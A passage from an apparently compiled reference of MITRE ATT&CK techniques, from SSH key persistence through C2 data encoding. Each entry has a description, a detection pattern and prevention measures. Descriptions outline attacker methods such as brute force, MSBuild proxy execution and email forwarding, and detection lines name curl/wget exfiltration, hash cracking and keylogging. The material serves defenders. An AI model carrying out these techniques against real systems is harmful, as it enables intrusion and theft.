Read more: https://attack.mitre.org/techniques/T1098/003

## T1098.004: Account Manipulation: SSH Authorized Keys
names: t1098.004; ssh authorized keys
Tactic: persistence, privilege escalation
Adversaries may modify the SSH authorized_keys file to maintain persistence on a victim host. Linux distributions, macOS, and ESXi hypervisors commonly use key-based authentication to secure the authentication process of SSH sessions for remote management. The authorized_keys file in SSH specifies the SSH keys that can be used for logging into the user account for which the file is configured. This file is usually found in the user's home directory under <user-home>/.ssh/authorized_keys (or, on ESXi, /etc/ssh/keys-<username>/authorized_keys). Users may edit the system’s SSH config file to modify the directives PubkeyAuthentication and RSAAuthentication to the value yes to ensure public key and RSA authentication are enabled, as well as modify the directive PermitRootLogin to the value yes to enable root authentication via SSH. The SSH config file is usually located under /etc/ssh/sshd_config.
Detect: Adversary attempts to gain persistence by modifying ~/.ssh/authorized_keys via shell, text editor, echo or redirected output.
Prevent:
- User Account Management: In cloud environments, ensure that only users who explicitly require the permissions to update instance metadata or configurations can do so.
- Restrict File and Directory Permissions: Restrict access to the authorized_keys file.
- Disable or Remove Feature or Program: Disable SSH if it is not necessary on a host or restrict SSH access for specific users/groups using /etc/ssh/sshd_config.
Read more: https://attack.mitre.org/techniques/T1098/004

## T1098.005: Account Manipulation: Device Registration
names: t1098.005; device registration
Tactic: persistence, privilege escalation
Adversaries may register a device to an adversary-controlled account. Devices may be registered in a multifactor authentication (MFA) system, which handles authentication to the network, or in a device management system, which handles device access and compliance.
MFA systems, such as Duo or Okta, allow users to associate devices with their accounts in order to complete MFA requirements. An adversary that compromises a user’s credentials may enroll a new device in order to bypass initial MFA requirements and gain persistent access to a network. In some cases, the MFA self-enrollment process may require only a username and password to enroll the account's first device or to enroll a device to an inactive account.
Detect: Adversary registers new devices to compromised user accounts to bypass MFA or conditional access policies via Azure Entra ID, Okta, or Duo self-enrollment portals.
Prevent:
- Multi-factor Authentication: Require multi-factor authentication to register devices in Entra ID.
Read more: https://attack.mitre.org/techniques/T1098/005

## T1098.006: Account Manipulation: Additional Container Cluster Roles
names: t1098.006; additional container cluster roles
Tactic: persistence, privilege escalation
An adversary may add additional roles or permissions to an adversary-controlled user or service account to maintain persistent access to a container orchestration system. For example, an adversary with sufficient permissions may create a RoleBinding or a ClusterRoleBinding to bind a Role or ClusterRole to a Kubernetes account. Where attribute-based access control (ABAC) is in use, an adversary with sufficient permissions may modify a Kubernetes ABAC policy to give the target account additional permissions.
This account modification may immediately follow Create Account or other malicious account activity. Adversaries may also modify existing Valid Accounts that they have compromised.
Detect: Detects assignment of high-privilege roles to user or service accounts via Kubernetes RoleBinding or ClusterRoleBinding objects, especially outside of CI/CD automation or from unknown IPs.
Prevent:
- Multi-factor Authentication: Require multi-factor authentication for user accounts integrated into container clusters through cloud deployments or via authentication protocols such as LDAP or SAML.
- User Account Management: Ensure that low-privileged accounts do not have permissions to add permissions to accounts or to update container cluster roles.
Read more: https://attack.mitre.org/techniques/T1098/006

## T1098.007: Account Manipulation: Additional Local or Domain Groups
names: t1098.007; additional local or domain groups
Tactic: persistence, privilege escalation
An adversary may add additional local or domain groups to an adversary-controlled account to maintain persistent access to a system or domain.
On Windows, accounts may use the net localgroup and net group commands to add existing users to local and domain groups. On Linux, adversaries may use the usermod command for the same purpose.
For example, accounts may be added to the local administrators group on Windows devices to maintain elevated privileges. They may also be added to the Remote Desktop Users group, which allows them to leverage Remote Desktop Protocol to log into the endpoints in the future. Adversaries may also add accounts to VPN user groups to gain future persistence on the network. On Linux, accounts may be added to the sudoers group, allowing them to persistently leverage Sudo and Sudo Caching for elevated privileges.
Detect: Detects unexpected use of usermod, gpasswd, or direct modification of /etc/group to elevate user group membership.
Read more: https://attack.mitre.org/techniques/T1098/007

## T1102: Web Service
names: t1102; web service
Tactic: command and control
Adversaries may use an existing, legitimate external Web service as a means for relaying data to/from a compromised system. Popular websites, cloud services, and social media acting as a mechanism for C2 may give a significant amount of cover due to the likelihood that hosts within a network are already communicating with them prior to a compromise. Using common services, such as those offered by Google, Microsoft, or Twitter, makes it easier for adversaries to hide in expected noise. Web service providers commonly use SSL/TLS encryption, giving adversaries an added level of protection.
Use of Web services may also protect back-end C2 infrastructure from discovery through malware binary analysis while also enabling operational resiliency (since this infrastructure may be dynamically changed).
Detect: Detects command-line tools, agents, or scripts making outbound HTTPS connections to popular web services like Discord, Slack, Dropbox, or Graph API in an unusual context.
Prevent:
- Network Intrusion Prevention: Network intrusion detection and prevention systems that use network signatures to identify traffic for specific adversary malware can be used to mitigate activity at the network level.
- Restrict Web-Based Content: Web proxies can be used to enforce external network communication policy that prevents use of unauthorized external services.
Read more: https://attack.mitre.org/techniques/T1102

## T1102.001: Web Service: Dead Drop Resolver
names: t1102.001; dead drop resolver
Tactic: command and control
Adversaries may use an existing, legitimate external Web service to host information that points to additional command and control (C2) infrastructure. Adversaries may post content, known as a dead drop resolver, on Web services with embedded (and often obfuscated/encoded) domains or IP addresses. Once infected, victims will reach out to and be redirected by these resolvers.
Popular websites and social media acting as a mechanism for C2 may give a significant amount of cover due to the likelihood that hosts within a network are already communicating with them prior to a compromise. Using common services, such as those offered by Google or Twitter, makes it easier for adversaries to hide in expected noise. Web service providers commonly use SSL/TLS encryption, giving adversaries an added level of protection.
Detect: Detection of a process or script that accesses a common web service to retrieve content containing obfuscated indicators of a secondary C2 server (dead drop resolver behavior).
Prevent:
- Restrict Web-Based Content: Web proxies can be used to enforce external network communication policy that prevents use of unauthorized external services.
- Network Intrusion Prevention: Network intrusion detection and prevention systems that use network signatures to identify traffic for specific adversary malware can be used to mitigate activity at the network level.
Read more: https://attack.mitre.org/techniques/T1102/001

## T1102.002: Web Service: Bidirectional Communication
names: t1102.002; bidirectional communication
Tactic: command and control
Adversaries may use an existing, legitimate external Web service as a means for sending commands to and receiving output from a compromised system over the Web service channel. Compromised systems may leverage popular websites and social media to host command and control (C2) instructions. Those infected systems can then send the output from those commands back over that Web service channel. The return traffic may occur in a variety of ways, depending on the Web service being utilized. For example, the return traffic may take the form of the compromised system posting a comment on a forum, issuing a pull request to development project, updating a document hosted on a Web service, or by sending a Tweet.
Detect: Non-interactive system processes making encrypted HTTPS connections to well-known web services followed by high outbound traffic volume or scripted upload patterns.
Prevent:
- Restrict Web-Based Content: Web proxies can be used to enforce external network communication policy that prevents use of unauthorized external services.
- Network Intrusion Prevention: Network intrusion detection and prevention systems that use network signatures to identify traffic for specific adversary malware can be used to mitigate activity at the network level.
Read more: https://attack.mitre.org/techniques/T1102/002

## T1102.003: Web Service: One-Way Communication
names: t1102.003; one-way communication
Tactic: command and control
Adversaries may use an existing, legitimate external Web service as a means for sending commands to a compromised system without receiving return output over the Web service channel. Compromised systems may leverage popular websites and social media to host command and control (C2) instructions. Those infected systems may opt to send the output from those commands back over a different C2 channel, including to another distinct Web service. Alternatively, compromised systems may return no output at all in cases where adversaries want to send instructions to systems and do not want a response.
Detect: Curl, wget, or custom HTTP clients initiated by uncommon user accounts or cron jobs to popular web services, with no observed response parsing logic.
Prevent:
- Restrict Web-Based Content: Web proxies can be used to enforce external network communication policy that prevents use of unauthorized external services.
- Network Intrusion Prevention: Network intrusion detection and prevention systems that use network signatures to identify traffic for specific adversary malware can be used to mitigate activity at the network level.
Read more: https://attack.mitre.org/techniques/T1102/003

## T1104: Multi-Stage Channels
names: t1104; multi-stage channels
Tactic: command and control
Adversaries may create multiple stages for command and control that are employed under different conditions or for certain functions. Use of multiple stages may obfuscate the command and control channel to make detection more difficult.
Remote access tools will call back to the first-stage command and control server for instructions. The first stage may have automated capabilities to collect basic host information, update tools, and upload additional files. A second remote access tool (RAT) could be uploaded at that point to redirect the host to the second-stage command and control server. The second stage will likely be more fully featured and allow the adversary to interact with the system through a reverse shell and additional RAT features.
Detect: Shell script or binary initiates curl/wget request to staging domain, writes output to disk or memory, and shortly afterward launches another process that establishes new outbound connection to a different IP or hostname.
Prevent:
- Network Intrusion Prevention: Network intrusion detection and prevention systems that use network signatures to identify traffic for specific adversary malware can be used to mitigate activity at the network level.
Read more: https://attack.mitre.org/techniques/T1104

## T1105: Ingress Tool Transfer
names: t1105; ingress tool transfer
Tactic: command and control
Adversaries may transfer tools or other files from an external system into a compromised environment. Tools or files may be copied from an external adversary-controlled system to the victim network through the command and control channel or through alternate protocols such as ftp. Once present, adversaries may also transfer/spread tools between victim devices within a compromised environment (i.e. Lateral Tool Transfer).
Detect: Shell-based tools (curl, wget, scp) initiate connections to external domains followed by creation of executable files on disk.
Prevent:
- Network Intrusion Prevention: Network intrusion detection and prevention systems that use network signatures to identify traffic for specific adversary malware or unusual data transfer over known protocols like FTP can be used to mitigate activity at the network level.
- Filter Network Traffic: Use network filtering to block outbound traffic from compromised systems to unapproved external destinations.
Read more: https://attack.mitre.org/techniques/T1105

## T1106: Native API
names: t1106; native api
Tactic: execution
Adversaries may interact with the native OS application programming interface (API) to execute behaviors. Native APIs provide a controlled means of calling low-level OS services within the kernel, such as those involving hardware/devices, memory, and processes. These native APIs are leveraged by the OS during system boot (when other system components are not yet initialized) as well as carrying out tasks and requests during routine operations.
Adversaries may abuse these OS API functions as a means of executing behaviors. Similar to Command and Scripting Interpreter, the native API and its hierarchy of interfaces provide mechanisms to interact with and utilize various components of a victimized system.
Detect: Userland processes invoking syscall-heavy libraries (libc, glibc) followed by fork, mmap, or ptrace behavior commonly associated with code injection or memory manipulation.
Prevent:
- Execution Prevention: Identify and block potentially malicious software executed that may be executed through this technique by using application control tools, like Windows Defender Application Control, AppLocker, or Software Restriction Policies where appropriate.
- Behavior Prevention on Endpoint: On Windows 10, enable Attack Surface Reduction (ASR) rules to prevent Office VBA macros from calling Win32 APIs.
Read more: https://attack.mitre.org/techniques/T1106

## T1110: Brute Force
names: t1110; brute force
Tactic: credential access
Adversaries may use brute force techniques to gain access to accounts when passwords are unknown or when password hashes are obtained. Without knowledge of the password for an account or set of accounts, an adversary may systematically guess the password using a repetitive or iterative mechanism. Brute forcing passwords can take place via interaction with a service that will check the validity of those credentials or offline against previously acquired credential data, such as password hashes.
Detect: Multiple authentication failures for valid or invalid users followed by success from same IP/user
Prevent:
- User Account Management: Proactively reset accounts that are known to be part of breached credentials either immediately, or after detecting bruteforce attempts.
- Account Use Policies: Set account lockout policies after a certain number of failed login attempts to prevent passwords from being guessed.
- Multi-factor Authentication: Use multi-factor authentication.
- Password Policies: Refer to NIST guidelines when creating password policies.
Read more: https://attack.mitre.org/techniques/T1110

## T1110.001: Brute Force: Password Guessing
names: t1110.001; password guessing
Tactic: credential access
Adversaries with no prior knowledge of legitimate credentials within the system or environment may guess passwords to attempt access to accounts. Without knowledge of the password for an account, an adversary may opt to systematically guess the password using a repetitive or iterative mechanism. An adversary may guess login credentials without prior knowledge of system or environment passwords during an operation by using a list of common passwords. Password guessing may or may not take into account the target's policies on password complexity or use policies that may lock accounts out after a number of failed attempts.
Guessing passwords can be a risky option because it could cause numerous authentication failures and account lockouts, depending on the organization's login failure policies.
Detect: Repeated failed SSH login attempts followed by a possible success from the same remote host
Prevent:
- Update Software: Upgrade management services to the latest supported and compatible version.
- Multi-factor Authentication: Use multi-factor authentication.
- Password Policies: Refer to NIST guidelines when creating password policies.
- Account Use Policies: Set account lockout policies after a certain number of failed login attempts to prevent passwords from being guessed.
Read more: https://attack.mitre.org/techniques/T1110/001

## T1110.002: Brute Force: Password Cracking
names: t1110.002; password cracking
Tactic: credential access
Adversaries may use password cracking to attempt to recover usable credentials, such as plaintext passwords, when credential material such as password hashes are obtained. OS Credential Dumping can be used to obtain password hashes, this may only get an adversary so far when Pass the Hash is not an option. Further, adversaries may leverage Data from Configuration Repository in order to obtain hashed credentials for network devices.
Techniques to systematically guess the passwords used to compute hashes are available, or the adversary may use a pre-computed rainbow table to crack hashes. Cracking hashes is usually done on adversary-controlled systems outside of the target network. The resulting plaintext password resulting from a successfully cracked hash may be used to log into systems, resources, and services to which the account has access.
Detect: Execution of hash cracking binaries or scripts (e.g., john, hashcat) following access to shadow file or dumped hashes
Prevent:
- Password Policies: Refer to NIST guidelines when creating password policies.
- Multi-factor Authentication: Use multi-factor authentication.
Read more: https://attack.mitre.org/techniques/T1110/002

## T1110.003: Brute Force: Password Spraying
names: t1110.003; password spraying
Tactic: credential access
Adversaries may use a single or small list of commonly used passwords against many different accounts to attempt to acquire valid account credentials. Password spraying uses one password (e.g. 'Password01'), or a small list of commonly used passwords, that may match the complexity policy of the domain. Logins are attempted with that password against many different accounts on a network to avoid account lockouts that would normally occur when brute forcing a single account with many passwords.
Typically, management services over commonly used ports are used when password spraying. Commonly targeted services include the following:
* SSH (22/TCP)
* Telnet (23/TCP)
* FTP (21/TCP)
* NetBIOS / SMB / Samba (139/TCP & 445/TCP)
* LDAP (389/TCP)
* Kerberos (88/TCP)
* RDP / Terminal Services (3389/TCP)
* HTTP/HTTP Management Services (80/TCP & 443/TCP)
* MSSQL (1433/TCP)
* Oracle (1521/TCP)
Detect: Authentication failures across different accounts using a repeated or similar password via SSH or PAM stack within a short window
Prevent:
- Multi-factor Authentication: Use multi-factor authentication.
- Password Policies: Refer to NIST guidelines when creating password policies.
- Account Use Policies: Set account lockout policies after a certain number of failed login attempts to prevent passwords from being guessed.
Read more: https://attack.mitre.org/techniques/T1110/003

## T1110.004: Brute Force: Credential Stuffing
names: t1110.004; credential stuffing
Tactic: credential access
Adversaries may use credentials obtained from breach dumps of unrelated accounts to gain access to target accounts through credential overlap. Occasionally, large numbers of username and password pairs are dumped online when a website or service is compromised and the user account credentials accessed. The information may be useful to an adversary attempting to compromise accounts by taking advantage of the tendency for users to use the same passwords across personal and business accounts.
Credential stuffing is a risky option because it could cause numerous authentication failures and account lockouts, depending on the organization's login failure policies.
Typically, management services over commonly used ports are used when stuffing credentials. Commonly targeted services include the following:
* SSH (22/TCP)
* Telnet (23/TCP)
* FTP (21/TCP)
* NetBIOS / SMB / Samba (139/TCP & 445/TCP)
Detect: Rapid login failures across different users from a single IP address, targeting SSH or PAM login with distinct username-password pairs
Prevent:
- Account Use Policies: Set account lockout policies after a certain number of failed login attempts to prevent passwords from being guessed.
- Password Policies: Refer to NIST guidelines when creating password policies.
- User Account Management: Proactively reset accounts that are known to be part of breached credentials either immediately, or after detecting bruteforce attempts.
- Multi-factor Authentication: Use multi-factor authentication.
Read more: https://attack.mitre.org/techniques/T1110/004

## T1111: Multi-Factor Authentication Interception
names: t1111; multi-factor authentication interception
Tactic: credential access
Adversaries may target multi-factor authentication (MFA) mechanisms, (i.e., smart cards, token generators, etc.) to gain access to credentials that can be used to access systems, services, and network resources. Use of MFA is recommended and provides a higher level of security than usernames and passwords alone, but organizations should be aware of techniques that could be used to intercept and bypass these security mechanisms.
If a smart card is used for multi-factor authentication, then a keylogger will need to be used to obtain the password associated with a smart card during normal use. With both an inserted card and access to the smart card password, an adversary can connect to a network resource using the infected system to proxy the authentication with the inserted hardware token.
Detect: Detection of unauthorized keylogger behavior through access to /dev/input, loading kernel modules (e.g., via insmod), or polling user input devices from non-user shells
Prevent:
- User Training: Remove smart cards when not in use.
Read more: https://attack.mitre.org/techniques/T1111

## T1112: Modify Registry
names: t1112; modify registry
Tactic: defense impairment, persistence
Adversaries may interact with the Windows Registry as part of a variety of other techniques to aid in defense evasion, persistence, and execution.
Access to specific areas of the Registry depends on account permissions, with some keys requiring administrator-level access. The built-in Windows command-line utility Reg may be used for local or remote Registry modification. Other tools, such as remote access tools, may also contain functionality to interact with the Registry through the Windows API.
Detect: Behavior chain involving abnormal registry modifications via CLI, PowerShell, WMI, or direct API calls, especially targeting persistence, privilege escalation, or defense evasion keys, potentially followed by service restart or process execution.
Prevent:
- Restrict Registry Permissions: Ensure proper permissions are set for Registry hives to prevent users from modifying keys for system components that may lead to privilege escalation.
Read more: https://attack.mitre.org/techniques/T1112

## T1113: Screen Capture
names: t1113; screen capture
Tactic: collection
Adversaries may attempt to take screen captures of the desktop to gather information over the course of an operation. Screen capturing functionality may be included as a feature of a remote access tool used in post-compromise operations. Taking a screenshot is also typically possible through native utilities or API calls, such as CopyFromScreen, xwd, or screencapture.
Detect: Use of tools like xwd or import to generate screenshots, especially under non-GUI parent processes.
Read more: https://attack.mitre.org/techniques/T1113

## T1114: Email Collection
names: t1114; email collection
Tactic: collection
Adversaries may target user email to collect sensitive information. Emails may contain sensitive data, including trade secrets or personal information, that can prove valuable to adversaries. Emails may also contain details of ongoing incident response operations, which may allow adversaries to adjust their techniques in order to maintain persistence or evade defenses. Adversaries can collect or forward email from mail servers or clients.
Detect: Detects file access to mbox/maildir files in conjunction with curl/wget/postfix execution, or anomalous shell scripts harvesting user mail directories.
Prevent:
- Multi-factor Authentication: Use of multi-factor authentication for public-facing webmail servers is a recommended best practice to minimize the usefulness of usernames and passwords to adversaries.
- Out-of-Band Communications Channel: Use secure out-of-band authentication methods to verify the authenticity of critical actions initiated via email, such as password resets, financial transactions, or access requests.
- Encrypt Sensitive Information: Use of encryption provides an added layer of security to sensitive information sent over email.
- Audit: Enterprise email solutions have monitoring mechanisms that may include the ability to audit auto-forwarding rules on a regular basis.
Read more: https://attack.mitre.org/techniques/T1114

## T1114.001: Email Collection: Local Email Collection
names: t1114.001; local email collection
Tactic: collection
Adversaries may target user email on local systems to collect sensitive information. Files containing email data can be acquired from a user’s local system, such as Outlook storage or cache files.
Outlook stores data locally in offline data files with an extension of .ost. Outlook 2010 and later supports .ost file sizes up to 50GB, while earlier versions of Outlook support up to 20GB. IMAP accounts in Outlook 2013 (and earlier) and POP accounts use Outlook Data Files (.pst) as opposed to .ost, whereas IMAP accounts in Outlook 2016 (and later) use .ost files. Both types of Outlook data files are typically stored in C:\Users\<username>\Documents\Outlook Files or C:\Users\<username>\AppData\Local\Microsoft\Outlook.
Detect: Detection focuses on processes that attempt to locate, access, or exfiltrate local Outlook data files (.pst/.ost) using file system access, native Windows utilities (e.g., PowerShell, WMI), or remote access tools with file browsing capabilities.
Prevent:
- Out-of-Band Communications Channel: Implement secure out-of-band alerts to notify security teams of unusual local email activities, such as mass forwarding or large attachments being sent, indicating potential data exfiltration attempts.
- Encrypt Sensitive Information: Use of encryption provides an added layer of security to sensitive information sent over email.
Read more: https://attack.mitre.org/techniques/T1114/001

## T1114.002: Email Collection: Remote Email Collection
names: t1114.002; remote email collection
Tactic: collection
Adversaries may target an Exchange server, Office 365, or Google Workspace to collect sensitive information. Adversaries may leverage a user's credentials and interact directly with the Exchange server to acquire information from within a network. Adversaries may also access externally facing Exchange services, Office 365, or Google Workspace to access email using credentials or access tokens. Tools such as MailSniper can be used to automate searches for specific keywords.
Detect: Detects adversaries accessing remote mail systems (e.g., Exchange Online, O365) using stolen credentials or OAuth tokens, followed by scripted access to mailbox contents via PowerShell, AADInternals, or unattended API queries.
Prevent:
- Out-of-Band Communications Channel: Use secure out-of-band authentication methods to verify the authenticity of critical actions initiated via email, such as password resets, financial transactions, or access requests.
- Encrypt Sensitive Information: Use of encryption provides an added layer of security to sensitive information sent over email.
- Multi-factor Authentication: Use of multi-factor authentication for public-facing webmail servers is a recommended best practice to minimize the usefulness of usernames and passwords to adversaries.
Read more: https://attack.mitre.org/techniques/T1114/002

## T1114.003: Email Collection: Email Forwarding Rule
names: t1114.003; email forwarding rule
Tactic: collection
Adversaries may set up email forwarding rules to collect sensitive information. Adversaries may abuse email forwarding rules to monitor the activities of a victim, steal information, and further gain intelligence on the victim or the victim’s organization to use as part of further exploits or operations. Furthermore, email forwarding rules can allow adversaries to maintain persistent access to victim's emails even after compromised credentials are reset by administrators. Most email clients allow users to create inbox rules for various email functions, including forwarding to a different recipient. These rules may be created through a local email application, a web interface, or by command-line interface. Messages can be forwarded to internal or external recipients, and there are no restrictions limiting the extent of this rule. Administrators may also create forwarding rules for user accounts with the same considerations and outcomes.
Detect: Modification of Thunderbird message filters file or execution of CLI tools (e.g., formail/procmail) that alter .forward behavior.
Prevent:
- Disable or Remove Feature or Program: Consider disabling external email forwarding.
- Encrypt Sensitive Information: Use of encryption provides an added layer of security to sensitive information sent over email.
- Audit: Enterprise email solutions have monitoring mechanisms that may include the ability to audit auto-forwarding rules on a regular basis.
- Out-of-Band Communications Channel: Use secure out-of-band authentication methods to verify the authenticity of critical actions initiated via email, such as password resets, financial transactions, or access requests.
Read more: https://attack.mitre.org/techniques/T1114/003

## T1115: Clipboard Data
names: t1115; clipboard data
Tactic: collection
Adversaries may collect data stored in the clipboard from users copying information within or between applications.
For example, on Windows adversaries can access clipboard data by using clip.exe or Get-Clipboard. Additionally, adversaries may monitor then replace users’ clipboard with their data (e.g., Transmitted Data Manipulation).
macOS and Linux also have commands, such as pbpaste, to grab clipboard contents.
Detect: Detection of xclip or xsel access to clipboard buffers outside of user terminal context, especially when chained to staging (gzip, base64) or network exfiltration (curl, scp).
Read more: https://attack.mitre.org/techniques/T1115

## T1119: Automated Collection
names: t1119; automated collection
Tactic: collection
Once established within a system or network, an adversary may use automated techniques for collecting internal data. Methods for performing this technique could include use of a Command and Scripting Interpreter to search for and copy information fitting set criteria such as file type, location, or name at specific time intervals.
In cloud-based environments, adversaries may also use cloud APIs, data pipelines, command line interfaces, or extract, transform, and load (ETL) services to automatically collect data.
This functionality could also be built into remote access tools.
This technique may incorporate use of other techniques such as File and Directory Discovery and Lateral Tool Transfer to identify and move files, as well as Cloud Service Dashboard and Cloud Storage Object Discovery to identify resources in cloud environments.
Detect: Repeated or automated access to user document directories or clipboard using shell scripts or utilities like xclip/pbpaste.
Prevent:
- Remote Data Storage: Encryption and off-system storage of sensitive information may be one way to mitigate collection of files, but may not stop an adversary from acquiring the information if an intrusion persists over a long period of time and the adversary is able to discover and access the data through other means.
- Encrypt Sensitive Information: Encryption and off-system storage of sensitive information may be one way to mitigate collection of files, but may not stop an adversary from acquiring the information if an intrusion persists over a long period of time and the adversary is able to discover and access the data through other means.
Read more: https://attack.mitre.org/techniques/T1119

## T1120: Peripheral Device Discovery
names: t1120; peripheral device discovery
Tactic: discovery
Adversaries may attempt to gather information about attached peripheral devices and components connected to a computer system. Peripheral devices could include auxiliary resources that support a variety of functionalities such as keyboards, printers, cameras, smart card readers, or removable storage. The information may be used to enhance their awareness of the system and network environment or may be used for further actions.
Detect: Enumeration of USB and other peripheral hardware via udevadm, lshw, or /sys or /proc interfaces in proximity to collection or mounting behavior.
Read more: https://attack.mitre.org/techniques/T1120

## T1123: Audio Capture
names: t1123; audio capture
Tactic: collection
An adversary can leverage a computer's peripheral devices (e.g., microphones and webcams) or applications (e.g., voice and video call services) to capture audio recordings for the purpose of listening into sensitive conversations to gather information.
Malware or scripts may be used to interact with the devices through an available API provided by the operating system or an application to capture audio. Audio files may be written to disk and exfiltrated later.
Detect: Processes accessing ALSA/PulseAudio devices or executing audio capture binaries like 'arecord', followed by file creation or suspicious child process spawning.
Read more: https://attack.mitre.org/techniques/T1123

## T1124: System Time Discovery
names: t1124; system time discovery
Tactic: discovery
An adversary may gather the system time and/or time zone settings from a local or remote system. The system time is set and stored by services, such as the Windows Time Service on Windows or systemsetup on macOS. These time settings may also be synchronized between systems and services in an enterprise network, typically accomplished with a network time server within a domain.
System time information may be gathered in a number of ways, such as with Net on Windows by performing net time \\hostname to gather the system time on a remote system. The victim's time zone may also be inferred from the current system time or gathered by using w32tm /tz. In addition, adversaries can discover device uptime through functions such as GetTickCount() to determine how long it has been since the system booted up.
Detect: A process (often spawned by a shell, interpreter, or malware implant) executes time discovery via commands (date, timedatectl, hwclock, cat /etc/timezone, /proc/uptime) or direct syscalls (time(), clock_gettime) and is (optionally) followed by scheduled task creation/modification (crontab, at) or conditional sleep logic.
Read more: https://attack.mitre.org/techniques/T1124

## T1125: Video Capture
names: t1125; video capture
Tactic: collection
An adversary can leverage a computer's peripheral devices (e.g., integrated cameras or webcams) or applications (e.g., video call services) to capture video recordings for the purpose of gathering information. Images may also be captured from devices or applications, potentially in specified intervals, in lieu of video files.
Malware or scripts may be used to interact with the devices through an available API provided by the operating system or an application to capture video or images. Video or image files may be written to disk and exfiltrated later. This technique differs from Screen Capture due to use of specific devices or applications for video recording rather than capturing the victim's screen.
In macOS, there are a few different malware samples that record the user's webcam such as FruitFly and Proton.
Detect: A process opens/reads /dev/video* (V4L2), performs ioctl/read loops, writes large/continuous video artifacts to disk, and/or quickly establishes outbound connections for exfiltration.
Read more: https://attack.mitre.org/techniques/T1125

## T1127: Trusted Developer Utilities Proxy Execution
names: t1127; trusted developer utilities proxy execution
Tactic: stealth, execution
Adversaries may take advantage of trusted developer utilities to proxy execution of malicious payloads. There are many utilities used for software development related tasks that can be used to execute code in various forms to assist in development, debugging, and reverse engineering. These utilities may often be signed with legitimate certificates that allow them to execute on a system and proxy execution of malicious code through a trusted process that effectively bypasses application control solutions.
Detect: A trusted/signed developer utility (parent) is executed in a non-developer context and (a) spawns suspicious children (e.g., powershell.exe, cmd.exe, rundll32.exe, regsvr32.exe, wscript.exe), (b) loads unsigned/user-writable DLLs, (c) writes and then runs a new PE from user-writable paths, and/or (d) immediately makes outbound network connections.
Prevent:
- Execution Prevention: Certain developer utilities should be blocked or restricted if not required.
- Restrict Web-Based Content: Consider disabling software installation or execution from the internet via developer utilities.
- Disable or Remove Feature or Program: Specific developer utilities may not be necessary within a given environment and should be removed if not used.
Read more: https://attack.mitre.org/techniques/T1127

## T1127.001: Trusted Developer Utilities Proxy Execution: MSBuild
names: t1127.001
Tactic: stealth, execution
Adversaries may use MSBuild to proxy execution of code through a trusted Windows utility. MSBuild.exe (Microsoft Build Engine) is a software build platform used by Visual Studio. It handles XML formatted project files that define requirements for loading and building various platforms and configurations.
Adversaries can abuse MSBuild to proxy execution of malicious code. The inline task capability of MSBuild that was introduced in .NET version 4 allows for C# or Visual Basic code to be inserted into an XML project file. MSBuild will compile and execute the inline task. MSBuild.exe is a signed Microsoft binary, so when it is used this way it can execute arbitrary code and bypass application control defenses that are configured to allow MSBuild.exe execution.
Detect: MSBuild.exe is invoked outside expected developer/build contexts or with anomalous arguments (e.g., non-canonical paths, remote shares, Base64/obfuscated property values).
Prevent:
- Disable or Remove Feature or Program: MSBuild.exe may not be necessary within an environment and should be removed if not being used.
- Execution Prevention: Use application control configured to block execution of msbuild.exe if it is not required for a given system or network to prevent potential misuse by adversaries.
Read more: https://attack.mitre.org/techniques/T1127/001

## T1127.002: Trusted Developer Utilities Proxy Execution: ClickOnce
names: t1127.002
Tactic: stealth, execution
Adversaries may use ClickOnce applications (.appref-ms and .application files) to proxy execution of code through a trusted Windows utility. ClickOnce is a deployment that enables a user to create self-updating Windows-based .NET applications (i.e., .XBAP, .EXE, or .DLL) that install and run from a file share or web page with minimal user interaction. The application launches as a child process of DFSVC.EXE, which is responsible for installing, launching, and updating the application.
Because ClickOnce applications receive only limited permissions, they do not require administrative permissions to install. As such, adversaries may abuse ClickOnce to proxy execution of malicious code without needing to escalate privileges.
Detect: Abuse of ClickOnce applications where rundll32.exe invokes dfshim.dll with ShOpenVerbApplication or dfsvc.exe spawns unexpected child processes or loads unsigned modules.
Prevent:
- Disable or Remove Feature or Program: Disable ClickOnce installations from the internet using the following registry key:
- Restrict Web-Based Content: Disable ClickOnce installations from the internet using the following registry key:
- Code Signing: Enforce binary and application integrity with digital signature verification to prevent untrusted code from executing.
Read more: https://attack.mitre.org/techniques/T1127/002

## T1127.003: Trusted Developer Utilities Proxy Execution: JamPlus
names: t1127.003
Tactic: stealth, execution
Adversaries may use JamPlus to proxy the execution of a malicious script. JamPlus is a build utility tool for code and data build systems. It works with several popular compilers and can be used for generating workspaces in code editors such as Visual Studio.
Adversaries may abuse the JamPlus build utility to execute malicious scripts via a .jam file, which describes the build process and required dependencies. Because the malicious script is executed from a reputable developer tool, it may subvert application control security systems such as Smart App Control.
Detect: Abuse of JamPlus.exe to launch malicious payloads via crafted .jam files, resulting in abnormal process creation, command execution, or artifact generation outside of standard development workflows.
Prevent:
- Execution Prevention: Consider blocking or restricting JamPlus if not required.
- Disable or Remove Feature or Program: JamPlus may not be necessary within a given environment and should be removed if not used.
Read more: https://attack.mitre.org/techniques/T1127/003

## T1129: Shared Modules
names: t1129; shared modules
Tactic: execution
Adversaries may execute malicious payloads via loading shared modules. Shared modules are executable files that are loaded into processes to provide access to reusable code, such as specific custom functions or invoking OS API functions (i.e., Native API).
Adversaries may use this functionality as a way to execute arbitrary payloads on a victim system. For example, adversaries can modularize functionality of their malware into shared objects that perform various functions such as managing C2 network communications or execution of specific actions on objective.
The Linux & macOS module loader can load and execute shared objects from arbitrary local paths. This functionality resides in dlfcn.h in functions such as dlopen and dlsym. Although macOS can execute .so files, common practice uses .dylib files.
Detect: A process loads a shared object (.so) via dlopen/LD_PRELOAD/open from non-standard or temporary locations (e.g., /tmp, /dev/shm), especially shortly after that .so is written or fetched, or linked via manipulated environment variables (LD_PRELOAD/LD_LIBRARY_PATH).
Prevent:
- Execution Prevention: Identify and block potentially malicious software executed through this technique by using application control tools capable of preventing unknown modules from being loaded.
Read more: https://attack.mitre.org/techniques/T1129

## T1132: Data Encoding
names: t1132; data encoding
Tactic: command and control
Adversaries may encode data to make the content of command and control traffic more difficult to detect. Command and control (C2) information can be encoded using a standard data encoding system. Use of data encoding may adhere to existing protocol specifications and includes use of ASCII, Unicode, Base64, MIME, or other binary-to-text and character encoding systems. Some data encoding systems may also result in data compression, such as gzip.
Detect: Custom scripts or processes encode outbound traffic using gzip, Base64, or hex prior to exfiltration via curl, wget, or custom sockets.
Prevent:
- Network Intrusion Prevention: Network intrusion detection and prevention systems that use network signatures to identify traffic for specific adversary malware can be used to mitigate activity at the network level.
Read more: https://attack.mitre.org/techniques/T1132

## T1132.001: Data Encoding: Standard Encoding
names: t1132.001; standard encoding
Tactic: command and control
